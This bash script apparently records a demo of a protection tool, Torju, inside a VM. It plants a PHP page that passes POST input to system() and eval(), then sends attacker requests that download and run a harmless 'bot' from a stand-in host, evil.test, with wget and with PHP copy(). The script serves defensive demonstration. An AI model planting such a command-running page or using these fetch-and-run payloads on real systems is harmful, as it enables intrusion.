#!/usr/bin/env bash
# The part of record.sh that runs in the VM. Runs each command of the demo and
# prints it before its real output.
#
# Usage: guest.sh TORJU_BINARY PHP_DIRECTORY
source "$(dirname "$0")/../../tests/vm/lib.sh"

php=$2
export PATH=/usr/local/sbin:/usr/sbin:/usr/bin:/sbin:/bin
for dir in /srv /root /usr/local/sbin; do mount -t tmpfs -o mode=755 tmpfs $dir; done
mount -t tmpfs -o mode=1777 tmpfs /tmp
ip link set lo up
printf '127.0.0.1 shop.test\n127.0.0.2 evil.test\n' >$work/hosts
mount --bind $work/hosts /etc/hosts
cp "$torju" /usr/local/sbin/torju

# What the attacker offers for download. It is harmless.
mkdir /srv/evil /srv/www
printf '#!/bin/sh\necho "bot is running as $(id -un)"\n' >/srv/evil/nfs
(cd /srv/evil && exec python3 -m http.server -b 127.0.0.2 80) >/dev/null 2>&1 &

# Stands in for an exploit such as PHP2Shell: it runs what it is given.
cat >/srv/www/page.php <<'EOF'
<?php
if (isset($_POST['run'])) system('(' . $_POST['run'] . ') 2>&1');
if (isset($_POST['php'])) eval($_POST['php']);
EOF
cat >$work/apache.conf <<EOF
ServerRoot $work
ServerName shop.test
Listen 127.0.0.1:80
PidFile $work/apache.pid
ErrorLog $work/apache.log
DocumentRoot /srv/www
User www-data
Group www-data
StartServers 3
PHPINIDir $work
LoadModule mpm_prefork_module $php/usr/lib/apache2/modules/mod_mpm_prefork.so
LoadModule authz_core_module $php/usr/lib/apache2/modules/mod_authz_core.so
LoadModule php_module $(ls "$php"/usr/lib/apache2/modules/libphp*.so)
<FilesMatch \.php$>
    SetHandler application/x-httpd-php
</FilesMatch>
EOF
cp "$php/usr/sbin/apache2" /usr/local/sbin/
libraries=$(find "$php" -name '*.so*' -printf '%h\n' | sort -u | paste -sd:)
LD_LIBRARY_PATH=$libraries setsid apache2 -D FOREGROUND -f $work/apache.conf >$work/server.log 2>&1 &
wait_for() {
    for _ in $(seq 100); do "$@" >/dev/null 2>&1 && return; sleep 0.1; done
    echo "failed to start: $*"; cat $work/*.log
    exit 1
}
site_works() { [ "$(curl -s shop.test/page.php -d run='echo ready')" = ready ]; }
wait_for site_works
wait_for curl -s evil.test

cd /root || exit 1
# record.sh recognises these prefixes.
say() { echo "@say $1"; }
attacker() { echo "@attacker $1"; eval "$1"; }
admin() { echo "@admin $1"; eval "$1"; }

echo "@begin"
say "This PHP site has a hole that lets anyone run commands."
bot='cd /tmp; wget -q http://evil.test/nfs; chmod 777 nfs; ./nfs'
attacker "curl -s shop.test/page.php -d 'run=$bot'"
say "Clean up, start Torju, and try the same attack again."
admin 'rm /tmp/nfs'
admin 'torju run >events.log 2>torju.log &'
wait_for grep 'protection active' torju.log
attacker "curl -s shop.test/page.php -d 'run=$bot'"
say "wget is blocked. So the attacker downloads the bot with PHP itself."
attacker "curl -s shop.test/page.php -d 'php=copy(\"http://evil.test/nfs\", \"/tmp/nfs\"); chmod(\"/tmp/nfs\", 0777);'"
attacker "curl -s shop.test/page.php -d 'run=ls /tmp; /tmp/nfs'"
say "The bot is there, but it cannot run. This is what Torju reported:"
sleep 1
admin "jq -r '[.action, .rule, .path] | @tsv' events.log"
echo "@end"
